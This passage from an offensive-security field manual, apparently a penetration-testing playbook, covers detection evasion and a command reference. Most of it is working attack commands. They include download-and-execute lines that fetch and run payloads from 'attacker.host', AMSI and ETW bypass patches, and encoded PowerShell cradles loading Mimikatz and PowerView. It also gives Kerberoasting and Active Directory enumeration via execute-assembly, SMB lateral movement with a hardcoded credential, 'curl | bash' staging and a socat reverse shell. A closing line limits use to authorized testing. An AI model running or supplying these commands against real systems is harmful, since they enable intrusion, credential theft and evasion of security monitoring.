    HKCU\SOFTWARE\[any added keys]

[ ] Verify all port forwards/listeners are closed:
    ss -tulnp (Linux)
    netstat -ano (Windows)
```

---

## §15 — DETECTION BYPASS & EVASION

### Living-off-the-Land (LOLBins) for Lateral/Tunneling

**Why:** Native Windows binaries — no new file hash; signed by Microsoft; lower EDR trigger rate

```cmd
:: ─────────────────────────────────────────────────────────────
:: FILE DOWNLOAD WITHOUT TOOLS
:: ─────────────────────────────────────────────────────────────

:: certutil (most detected now but still works in many envs)
certutil -urlcache -split -f http://attacker.host/tool.exe C:\Temp\tool.exe

:: bitsadmin (background intelligent transfer)
bitsadmin /transfer ghostjob /download /priority normal ^
    http://attacker.host/tool.exe C:\Temp\tool.exe

:: PowerShell download cradles
powershell -c "IWR -Uri http://attacker.host/tool.exe -OutFile C:\Temp\tool.exe"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://attacker/t.exe','C:\Temp\t.exe')"

:: msiexec (executes remote MSI)
msiexec /i http://attacker.host/payload.msi /quiet

:: ─────────────────────────────────────────────────────────────
:: EXECUTION WITHOUT DROPPING FILES
:: ─────────────────────────────────────────────────────────────

:: mshta — execute remote HTA
mshta http://attacker.host/payload.hta

:: regsvr32 — COM scriptlet (Squiblydoo)
regsvr32 /s /n /u /i:http://attacker.host/payload.sct scrobj.dll

:: wmic — remote process creation
wmic /node:target.host process call create "powershell -enc BASE64PAYLOAD"

:: sc — remote service
sc \\target.host create svcname binPath= "C:\Windows\System32\cmd.exe /c payload.exe"
sc \\target.host start svcname

:: ─────────────────────────────────────────────────────────────
:: FILE COPY / STAGING VIA SMB
:: ─────────────────────────────────────────────────────────────
net use \\target.host\C$ /user:DOMAIN\admin Password1
copy payload.exe \\target.host\C$\Windows\Temp\svc.exe
net use \\target.host\C$ /delete
```

---

### In-Memory Execution (Windows)

```powershell
# ─────────────────────────────────────────────────────────────
# AMSI BYPASS (test before running any AV-detected script)
# ─────────────────────────────────────────────────────────────

# Method 1 — amsiInitFailed field
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Method 2 — amsiContext patch
$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b=$a.GetField('amsiContext',[Reflection.BindingFlags]'NonPublic,Static').GetValue($null)
[Runtime.InteropServices.Marshal]::WriteInt32([IntPtr]($b.ToInt64()+0x10),0xFFFFFFFF)

# Method 3 — ETW patch (also disable event tracing)
$a=[Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider')
$b=$a.GetField('etwProvider','NonPublic,Static').GetValue($null)
[System.Diagnostics.Eventing.EventProvider].GetField('m_enabled','NonPublic,Instance').SetValue($b,0)

# ─────────────────────────────────────────────────────────────
# DOWNLOAD CRADLES (no disk write)
# ─────────────────────────────────────────────────────────────
IEX (New-Object Net.WebClient).DownloadString('http://attacker.host/Invoke-Mimikatz.ps1')
IEX (IRM http://attacker.host/PowerView.ps1)

# Encoded command (bypass simple string detection)
$cmd = "IEX (IRM http://attacker.host/payload.ps1)"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$enc = [Convert]::ToBase64String($bytes)
powershell.exe -EncodedCommand $enc

# ─────────────────────────────────────────────────────────────
# EXECUTE-ASSEMBLY (C2 — Cobalt Strike / Havoc / Sliver)
# ─────────────────────────────────────────────────────────────
# Runs .NET assemblies in memory — no disk touch
execute-assembly /opt/tools/Rubeus.exe kerberoast /format:hashcat
execute-assembly /opt/tools/SharpHound.exe -c all --zipfilename bh.zip
execute-assembly /opt/tools/Seatbelt.exe -group=all
execute-assembly /opt/tools/SharpView.exe Get-DomainUser -SPN
```

---

### PowerShell Execution Policy Bypass

```powershell
# All bypass execution policy
powershell -ExecutionPolicy Bypass -File script.ps1
powershell -ep bypass -c "IEX (IRM http://attacker/script.ps1)"

# In-process bypass (from existing PS session)
Set-ExecutionPolicy Bypass -Scope Process -Force

# Pipe stdin
Get-Content script.ps1 | powershell -

# Encoded
powershell -EncodedCommand <base64>

# PowerShell 2.0 downgrade (no ScriptBlock logging)
powershell -Version 2 -Command "IEX (IRM http://attacker/script.ps1)"
```

---

## §16 — MASTER COMMAND REFERENCE

### Network Discovery One-Liners

```bash
# ══════ LINUX — HOST DISCOVERY ══════════════════════════════════

# fping ICMP sweep (fastest)
fping -a -g 10.10.10.0/24 2>/dev/null

# nmap host discovery
nmap -sn 10.10.10.0/24 --min-parallelism 100

# Bash TCP ping sweep (no root required)
for h in $(seq 1 254); do
  (bash -c "echo >/dev/tcp/10.10.10.$h/80" 2>/dev/null && echo "80 OPEN: 10.10.10.$h") &
done; wait

# Combined: ICMP + TCP 80/443/445 sweep
for ip in $(seq 1 254); do
  target="10.10.10.$ip"
  { ping -c1 -W1 $target &>/dev/null || \
    bash -c "echo >/dev/tcp/$target/80" 2>/dev/null || \
    bash -c "echo >/dev/tcp/$target/445" 2>/dev/null; } \
    && echo "ALIVE: $target" &
done; wait

# Nmap through proxychains (TCP connect, no SYN)
proxychains4 -q nmap -sT -Pn -n --open -p 22,80,443,445,3389,5985,8080,8443 10.10.10.0/24
```

```powershell
# ══════ WINDOWS — HOST DISCOVERY ═══════════════════════════════

# ICMP sweep
1..254 | ForEach-Object {
  $ip = "10.10.10.$_"
  if (Test-Connection $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
    Write-Host "ALIVE: $ip" -ForegroundColor Green
  }
}

# TCP port scan
$target = "10.10.10.20"
1..65535 | ForEach-Object {
  $port = $_
  try {
    $t = New-Object System.Net.Sockets.TcpClient($target, $port)
    Write-Host "OPEN: $port"
    $t.Close()
  } catch {}
}

# Common ports fast sweep
80,443,445,22,3389,5985,8080,8443,21,25,1433,3306 | ForEach-Object {
  $port = $_
  try {
    $t = [System.Net.Sockets.TcpClient]::new("10.10.10.20", $port)
    Write-Host "OPEN: $port" -ForegroundColor Green
    $t.Close()
  } catch {}
}
```

---

### File Transfer Quick Reference

```bash
# ══════ ATTACKER — SERVE FILES ══════════════════════════════════
python3 -m http.server 80
python3 -m http.server 443                    # Non-SSL 443 (proxies may not care)
ruby -run -e httpd . -p 80
php -S 0.0.0.0:80

# SMB server (for Windows targets)
impacket-smbserver share /tmp/share -smb2support
impacket-smbserver share /tmp/share -smb2support -username user -password pass

# ══════ LINUX TARGET — DOWNLOAD ══════════════════════════════════
wget -q http://attacker.host/tool -O /tmp/tool && chmod +x /tmp/tool
curl -s -o /tmp/tool http://attacker.host/tool && chmod +x /tmp/tool
curl -s http://attacker.host/tool | bash              # STDIN exec (no disk)

# Through tunnel
scp -o ProxyJump=pivot user@target:/etc/passwd /tmp/
rsync -avz -e "ssh -J pivot" user@target:/var/www/ /tmp/web/

# ══════ WINDOWS TARGET — DOWNLOAD ════════════════════════════════
# PowerShell
IWR -Uri http://attacker.host/tool.exe -OutFile C:\Temp\tool.exe
(New-Object Net.WebClient).DownloadFile("http://attacker/t.exe","C:\Temp\t.exe")

# Via SMB (after impacket-smbserver)
copy \\attacker.host\share\tool.exe C:\Temp\tool.exe

# certutil
certutil -urlcache -split -f http://attacker.host/tool.exe C:\Temp\tool.exe

# ══════ BASE64 TRANSFER (no binary channel needed) ═══════════════

# Linux encode
cat binary_file | base64 | tr -d '\n'

# Linux decode
echo 'BASE64STRING' | base64 -d > binary_file

# Windows PowerShell encode
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\tool.exe"))

# Windows PowerShell decode
[IO.File]::WriteAllBytes("C:\Temp\tool.exe", [Convert]::FromBase64String("BASE64STRING"))

# ══════ NETCAT TRANSFER ══════════════════════════════════════════
# Receiver: nc -lvnp 4444 > received_file
# Sender:   nc target.host 4444 < send_file
```

---

### Quick Shell Upgrades

```bash
# Linux — upgrade dumb shell to full TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z → stty raw -echo; fg → reset → export TERM=xterm

# Socat full TTY (best)
# Attacker: socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# Target:   socat TCP:attacker.host:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# Script command
script /dev/null -c bash

# rlwrap (just wraps with readline — basic improvement)
rlwrap nc -lvnp 4444
```

---

### Common Port Reference

|Port|Service|Lateral Use|
|---|---|---|
|22|SSH|Tunneling, key-based lateral|
|135|MSRPC/DCOM|DCOM lateral, WMI auth|
|139/445|SMB|PsExec, smbexec, wmiexec, shares|
|389/636|LDAP/LDAPS|AD enumeration|
|443|HTTPS|C2, Chisel, Ligolo tunnels|
|1433|MSSQL|xp_cmdshell lateral|
|3306|MySQL|Cred dump, UDF escalation|
|3389|RDP|GUI lateral, session hijack|
|4444/4445|Common reverse shell|Catch callbacks|
|5985/5986|WinRM|evil-winrm, PSSession|
|6379|Redis|RCE via config write|
|8080/8443|Alt-HTTP/HTTPS|Chisel, app lateral|
|47001|WinRM alt|PSRemoting|

---

## TOOL DOWNLOAD REFERENCE

|Tool|Source|Notes|
|---|---|---|
|Chisel|`github.com/jpillora/chisel`|Single binary Linux/Windows|
|Ligolo-ng|`github.com/nicocha30/ligolo-ng`|Proxy + Agent binaries|
|Impacket|`github.com/fortra/impacket`|`pip install impacket`|
|evil-winrm|`github.com/Hackplayers/evil-winrm`|`gem install evil-winrm`|
|CrackMapExec|`github.com/mpgn/CrackMapExec`|`pipx install crackmapexec`|
|Rubeus|`github.com/GhostPack/Rubeus`|Compile from source|
|BloodHound|`github.com/BloodHoundAD/BloodHound`|`pip install bloodhound`|
|sshuttle|`github.com/sshuttle/sshuttle`|`pip install sshuttle`|
|Sliver|`github.com/BishopFox/sliver`|Full C2 framework|
|dnscat2|`github.com/iagox86/dnscat2`|DNS C2|
|socat|`apt install socat`|Usually pre-installed|
|plink.exe|`chiark.greenend.org.uk/~sgtatham/putty`|Windows SSH|

---

_Ghost Ops Security LLC — Authorized Penetration Testing Use Only_  
_Veteran-Owned Offensive Security_
